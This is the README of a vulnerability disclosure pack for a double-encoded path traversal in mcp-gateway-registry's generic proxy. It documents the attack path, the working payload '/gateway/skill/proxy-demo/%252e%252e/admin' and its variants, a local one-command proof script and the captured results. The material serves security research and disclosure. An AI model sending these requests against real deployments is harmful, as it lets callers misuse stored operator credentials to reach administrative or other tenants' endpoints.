# mcp-gateway-registry-cve — MCPGW-GP-01 proof pack

CVE submission pack for a confirmed generic-proxy path-escape vulnerability in
[agentic-community/mcp-gateway-registry](https://github.com/agentic-community/mcp-gateway-registry).

Verified against repository HEAD `426369ac0e3ac118181a105ae951700a4f590005`
(`1.40.0-10-g426369ac`, 2026-12-14). The proof runs locally with real nginx and
the real guard/URL/header helpers extracted from HEAD. No remote deployment was
tested and no vendor report was sent.

Private repository: <https://github.com/Teycir/mcp-gateway-registry-cve>.

## Index

| Item | Entry point |
|---|---|
| Finding | `MCPGW-GP-01` — generic-proxy encoded path traversal with stored upstream credentials |
| Draft advisory | [`cve-submission/advisory.md`](cve-submission/advisory.md) |
| One-command proof | [`pocs/run_local_proof.sh`](pocs/run_local_proof.sh) |
| Timeline | [Timeline](#timeline) |
| Evidence | [`evidence/`](evidence/) · [`evidence/proof-output.txt`](evidence/proof-output.txt) |
| Disclosure status | [Disclosure status](#disclosure-status) · [`disclosure/contact-log.md`](disclosure/contact-log.md) |

## Contents

- [Index](#index)
- [Contents](#contents)
- [Timeline](#timeline)
- [Vulnerabilities found](#vulnerabilities-found)
- [The bug, simply](#the-bug-simply)
- [Attack path](#attack-path)
- [Potential harm](#potential-harm)
- [Affected](#affected)
- [Severity](#severity)
- [What is proven](#what-is-proven)
- [Repo layout](#repo-layout)
- [Reproduce](#reproduce)
- [Report metadata](#report-metadata)
- [Disclosure status](#disclosure-status)
- [Evidence](#evidence)
- [License](#license)

## Timeline

| UTC | Event | Proof |
|---|---|---|
| 2026-12-14T15:46:40-05:00 | Audited target HEAD `426369ac0e3ac118181a105ae951700a4f590005` (`1.40.0-10-g426369ac`) | `evidence/source_snippets.txt` |
| 2026-12-14T22:09Z–22:10Z | First local end-to-end proof with nginx 1.24.0, uvicorn and the extracted repository helpers | `evidence/proof-output.txt` |
| 2026-12-14T22:21Z | Clean reproducible proof rerun from `pocs/run_local_proof.sh` | `evidence/proof-output.txt`, `evidence/hop-records.jsonl` |
| 2026-12-14T23:05:51Z | Private GitHub repository `Teycir/mcp-gateway-registry-cve` created with description and topics; proof pack pushed to the private remote | <https://github.com/Teycir/mcp-gateway-registry-cve> |

No vendor notification, CVE request, public release or external report has been
sent.

## Vulnerabilities found

| ID | Vulnerability | Severity | CVSS 3.1 | Status |
|---|---|---|---|---|
| MCPGW-GP-01 | Generic-proxy encoded path traversal reaches sibling paths on the target host with stored upstream credentials | High (configuration-dependent; feature off by default) | 8.2 provisional `CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:C/C:H/I:H/A:N` | Confirmed locally; no vendor contact; no CVE |
| — | OBS-01: generic-proxy INFO log writes request-derived `entity_path` without escaping (`auth_server/server.py:11734`) | Informational | — | Hardening note; not claimed as a verified finding |

Details and PoCs: [`cve-submission/advisory.md`](cve-submission/advisory.md) ·
[`cve-submission/report_20261214_221605.md`](cve-submission/report_20261214_221605.md) ·
[`disclosure/contact-log.md`](disclosure/contact-log.md)

## The bug, simply

The generic proxy lets the gateway call an external REST backend with stored
operator credentials. The registered target URL includes a base path, for
example `https://backend.example/v1`. The gateway must keep the request inside
that base path.

The path checks reject only a literal `..` segment after ASGI decoding. They do
not reject encoded dots or encoded separators, and the host check does not check
the path. A double-encoded `..` (`%252e%252e`) survives as `%2e%2e` in
`entity_path`, passes both checks, and becomes part of the outbound URL. A
backend that decodes and normalizes dot segments resolves the escaped path to
a sibling endpoint, such as `/admin`, while the stored operator credential is
still attached.

## Attack path

```text
client: GET /gateway/skill/proxy-demo/%252e%252e/admin
  -> nginx generic location (proxy_pass /proxy/skill/skills/proxy-demo/)
  -> ASGI entity_path = "skills/proxy-demo/%2e%2e/admin"
  -> verify_generic_proxy_token: literal ".." split check passes
  -> _build_generic_outbound_url: literal ".."/scheme/@ checks pass
  -> _assert_outbound_host_pinned: scheme/host/port equal, path not checked
  -> vend: signed upstream URL equals registered base URL; operator header returned
  -> outbound: http://backend/v1/%2e%2e/admin?fixed=operator
  -> backend normalizes path -> /admin with Authorization: Bearer <operator key>
```

## Potential harm

- **Credential and authorization boundary bypass:** an authorized caller can
  use the operator's stored upstream credential against sibling paths on the
  same host, including another tenant path or an internal admin path.
- **Read and write impact depends on the backend:** the proof demonstrates a
  GET to `/admin` returning a marker. Generic-proxy tokens are method-bound,
  but a caller can request a token for any method the entity allows; write or
  admin impact was not live-tested.
- **No cross-host SSRF demonstrated:** the host-pin check still keeps scheme,
  host and port on the pinned target. The bypass is path confinement within
  one origin.
- **Exposure conditions:** `gateway_generic_proxy_enabled` is `false` by
  default. Exploitation also needs an authorized caller for a proxied entity
  with stored upstream headers, a path-scoped target URL, and a backend that
  normalizes decoded dot segments (for example nginx, Go HTTP handlers, or
  many API gateways).

## Affected

- `agentic-community/mcp-gateway-registry` HEAD
  `426369ac0e3ac118181a105ae951700a4f590005` (`1.40.0-10-g426369ac`, 2026-12-14)
- Vulnerable code: `auth_server/internal_request_token.py:630`,
  `auth_server/server.py:11231-11318`, `auth_server/server.py:11718-11740`
- Other versions with the same generic-proxy guard code may be affected; not
  systematically verified
- The generic-proxy feature is disabled by default
  (`registry/core/config.py:1679`, `docs/design/gateway-generic-proxy.md:418`)

## Severity

- **High when exploited conditions exist; Moderate by default** because the
  generic proxy is off by default.
- **CVSS 3.1: 8.2 provisional** —
  `CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:C/C:H/I:H/A:N`
- Conservative read-only alternative: **7.1** with `I:L`
  (`CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:C/C:H/I:L/A:N`).
- The score assumes a path-normalizing backend and sensitive sibling
  endpoints. The local proof exercised GET `/admin` only; it did not test a
  real backend, tenant isolation, or write requests. Ratings are the
  reporter's own and are not vendor-confirmed.

## What is proven

Tested locally against HEAD (`426369ac0e3ac118181a105ae951700a4f590005`):

1. **Front nginx** on `127.0.0.1:18080` uses the same location and
   `proxy_pass` URI shape as `NginxConfigService._create_generic_proxy_block()`.
2. **Auth-hop app** on `127.0.0.1:18081` runs the real functions extracted
   from HEAD: `verify_generic_proxy_token`, `_norm_path`,
   `_build_generic_outbound_url`, `_assert_outbound_host_pinned`, and the
   generic header strip/merge/assert helpers.
3. **Backend nginx** on `127.0.0.1:18082` normalizes request paths. It logs
   `$uri`, `$request_uri`, and the `Authorization` header.
4. A synthetic entity is bound to `skills/proxy-demo` with target
   `http://127.0.0.1:18082/v1?fixed=operator` and a synthetic stored operator
   header `Authorization: Bearer OPERATOR-SECRET-KEY`.

Verified cases:

| Case | Client path | Result |
|---|---|---|
| Baseline | `/gateway/skill/proxy-demo/reports` | `200`, backend `uri=/v1/reports`, operator header attached |
| Literal `..` | `/gateway/skill/proxy-demo/../admin` | `404` at front nginx |
| Single encoded | `/gateway/skill/proxy-demo/%2e%2e/admin` | `404` at front nginx |
| Double encoded | `/gateway/skill/proxy-demo/%252e%252e/admin` | **`200` `ADMIN_REACHED uri=/admin raw=/v1/%2e%2e/admin?fixed=operator`** with operator header |
| Mixed-case double | `/gateway/skill/proxy-demo/%252E%252E/admin` | **`200` `ADMIN_REACHED uri=/admin`** with operator header |
| Triple encoded | `/gateway/skill/proxy-demo/%25252e%25252e/admin` | `200`, backend `uri=/v1/%2e%2e/admin` (no escape) |

The auth hop recorded for the double-encoded exploit:

```json
{
  "raw_path": "/proxy/skill/skills/proxy-demo/%252e%252e/admin",
  "entity_path": "skills/proxy-demo/%2e%2e/admin",
  "bound_path": "skills/proxy-demo",
  "outbound_url": "http://127.0.0.1:18082/v1/%2e%2e/admin?fixed=operator",
  "forwarded_authorization": "Bearer OPERATOR-SECRET-KEY",
  "backend_status": 200,
  "backend_body": "ADMIN_REACHED uri=/admin raw=/v1/%2e%2e/admin?fixed=operator\n"
}
```

Simulated parts of the harness: internal token signature/decode is a stub; the
registry vend returns a fixed operator header (the vend URL cross-check is
unchanged because the signed upstream claim equals the registered base URL);
and the outbound hop uses localhost HTTP instead of the SSRF-pinned transport.
The path guard, URL builder, host check, header merge, nginx normalization,
and httpx request-target behavior are real.

## Repo layout

| Path | Contents |
|---|---|
| `advisory.json` | Machine-readable facts for agents and triage tools |
| `AGENTS.md` | Agent entry point and repository rules |
| `PRIORITY.md` | Authorship and disclosure record (no public timestamp yet) |
| `README.md` | Overview, findings, proof summary, reproduce steps |
| `cve-submission/` | Draft advisory, report, manifest and PoC copies |
| `disclosure/` | Contact log and empty draft/sent/received trees (nothing sent) |
| `evidence/` | Captured proof output, logs, configs, generated harness and code excerpts |
| `pocs/` | Portable local proof scripts and nginx harness builder |
| `priority-anchors/` | Placeholder; no public snapshot exists yet |
| `submission/` | Placeholder; no CNA/VulnCheck/VulDB submission filed yet |

## Reproduce

### One command

```bash
cd /home/teycir/Repos/mcp-gateway-registry-cve
./pocs/run_local_proof.sh
```

The script prepares everything it needs:

1. Uses the sibling checkout at `../mcp-gateway-registry`, or clones
   `agentic-community/mcp-gateway-registry` at the tested commit
   `426369ac0e3ac118181a105ae951700a4f590005` into `$WORKDIR/target-repo` if
   that checkout is missing.
2. Uses the current Python if it already has FastAPI, uvicorn, httpx, pydantic
   and PyJWT. If not, it creates a local virtual environment in `$WORKDIR/venv`
   and installs `pocs/requirements.txt` with `uv` or `pip`. It does not modify
   the system Python.
3. Uses system nginx, a cached local copy, or downloads the Ubuntu nginx package
   with `apt-get download nginx` and extracts it into `$WORKDIR/nginxroot` with
   `dpkg-deb -x`. It needs no root access.
4. Checks that loopback ports 18080, 18081 and 18082 are free.
5. Builds the harness from the real target helper functions, starts the local
   auth hop and both nginx instances, sends six raw requests, stops all
   processes, and checks the expected result automatically.

Expected final lines:

```text
[+] PROOF OK: 2 escaped request(s) reached /admin with the stored operator credential.
[+] Output saved in /tmp/mcp-gateway-registry-proof
```

The script exits non-zero if a required check fails. Full output is printed and
saved to `$WORKDIR/proof-output.txt` together with logs and hop records.

### Options

```bash
REPO_DIR=/path/to/mcp-gateway-registry \
WORKDIR=/tmp/mcp-gateway-registry-proof \
FRONT_PORT=28080 HOP_PORT=28081 BACKEND_PORT=28082 \
NGINX_BIN=/path/to/nginx \
./pocs/run_local_proof.sh
```

- `REPO_DIR` — target checkout (default: sibling `../mcp-gateway-registry`)
- `WORKDIR` — scratch/output directory (default: `/tmp/mcp-gateway-registry-proof`)
- `FRONT_PORT`, `HOP_PORT`, `BACKEND_PORT` — loopback ports; must be different
- `NGINX_BIN` — nginx binary; if empty the script finds or downloads nginx
- `FORCE_LOCAL_VENV=1` — force the local Python environment path
- `AUTO_CLONE=0` — fail instead of cloning if the target checkout is missing

The script binds only `127.0.0.1` and does not contact a remote deployment.
Expected exploit excerpt:

```text
CASE double-encoded: GET /gateway/skill/proxy-demo/%252e%252e/admin
HTTP/1.1 200 OK
...
ADMIN_REACHED uri=/admin raw=/v1/%2e%2e/admin?fixed=operator
```

## Report metadata

| Field | Value |
|---|---|
| Target | `agentic-community/mcp-gateway-registry` |
| Tested commit | `426369ac0e3ac118181a105ae951700a4f590005` (`1.40.0-10-g426369ac`) |
| Commit date | 2026-12-14 15:46:40 -0500 |
| Feature flag | `gateway_generic_proxy_enabled` (default `false`) |
| Proof environment | Ubuntu 24.04.5 LTS, Python 3.12.3, nginx 1.24.0 (Ubuntu), local loopback only |
| Scope | Source review + local end-to-end proof; no remote deployment tested |
| Status | Confirmed locally; draft pack; no external report sent |
| Finding ID | `MCPGW-GP-01` |
| CVE | none assigned or requested |

## Disclosure status

No vendor notification has been sent. The target repository's `SECURITY.md`
asks for reports to `aws-security@amazon.com`; sending any report requires
explicit user approval. This repository is private on GitHub at
<https://github.com/Teycir/mcp-gateway-registry-cve>; it has no public remote.
No CVE, GHSA, CNA case or vendor acknowledgement exists.
See [`disclosure/contact-log.md`](disclosure/contact-log.md).

## Evidence

- `evidence/proof-output.txt` — raw HTTP responses for all six cases plus hop records and logs
- `evidence/hop-records.jsonl` — one JSON record per request that reached the auth hop
- `evidence/backend-access.log` — backend nginx log showing normalized `$uri`, raw target and operator header
- `evidence/front-access.log` — front nginx access log
- `evidence/hop.log` — httpx request lines from the auth hop
- `evidence/front.conf`, `evidence/backend.conf`, `evidence/hop_app.py` — generated fixtures used in the captured run
- `evidence/source_snippets.txt` — vulnerable code excerpts with line numbers
- `evidence/environment.txt`, `evidence/nginx-version.txt` — environment record
- `evidence/SHA256SUMS.txt` — integrity manifest for `evidence/` (run `sha256sum -c evidence/SHA256SUMS.txt` from the repo root)

## License

[MIT License](LICENSE) — Copyright (c) 2026 Teycir
